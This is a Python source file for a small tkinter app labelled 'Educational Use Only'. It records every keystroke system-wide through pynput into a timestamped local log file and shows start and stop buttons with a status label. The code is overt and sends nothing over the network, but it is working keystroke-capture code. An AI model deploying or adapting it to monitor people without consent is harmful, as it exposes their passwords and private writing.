import tkinter as tk
from tkinter import messagebox
from pynput import keyboard
import threading
import logging
from datetime import datetime

class KeyloggerApp:
    def __init__(self, master):
        self.master = master
        self.master.title("Keylogger - Educational Use Only")
        self.master.geometry("300x150")
        self.master.resizable(True, True)

        self.logging = False
        self.listener = None

        self.log_file = f"keylog_{datetime.now().strftime('%Y-%m-%d_%H-%M-%S')}.txt"
        logging.basicConfig(filename=self.log_file, level=logging.DEBUG, format='%(asctime)s: %(message)s')

        self.label = tk.Label(master, text="Keylogger Status: OFF", fg="red")
        self.label.pack(pady=10)

        self.start_button = tk.Button(master, text="Start Logging", command=self.start_logging)
        self.start_button.pack(pady=5)

        self.stop_button = tk.Button(master, text="Stop Logging", command=self.stop_logging, state=tk.DISABLED)
        self.stop_button.pack(pady=5)

    def on_press(self, key):
        try:
            logging.info(f"Key pressed: {key.char}")
        except AttributeError:
            logging.info(f"Special key pressed: {key}")

    def start_logging(self):
        if not self.logging:
            self.logging = True
            self.label.config(text="Keylogger Status: ON", fg="green")
            self.start_button.config(state=tk.DISABLED)
            self.stop_button.config(state=tk.NORMAL)

            self.listener = keyboard.Listener(on_press=self.on_press)
            threading.Thread(target=self.listener.start, daemon=True).start()
            messagebox.showinfo("Started", f"Logging to {self.log_file}")

    def stop_logging(self):
        if self.logging:
            self.logging = False
            if self.listener:
                self.listener.stop()
                self.listener = None
            self.label.config(text="Keylogger Status: OFF", fg="red")
            self.start_button.config(state=tk.NORMAL)
            self.stop_button.config(state=tk.DISABLED)
            messagebox.showinfo("Stopped", "Keylogger has been stopped.")


if __name__ == "__main__":
    root = tk.Tk()
    app = KeyloggerApp(root)
    root.mainloop()
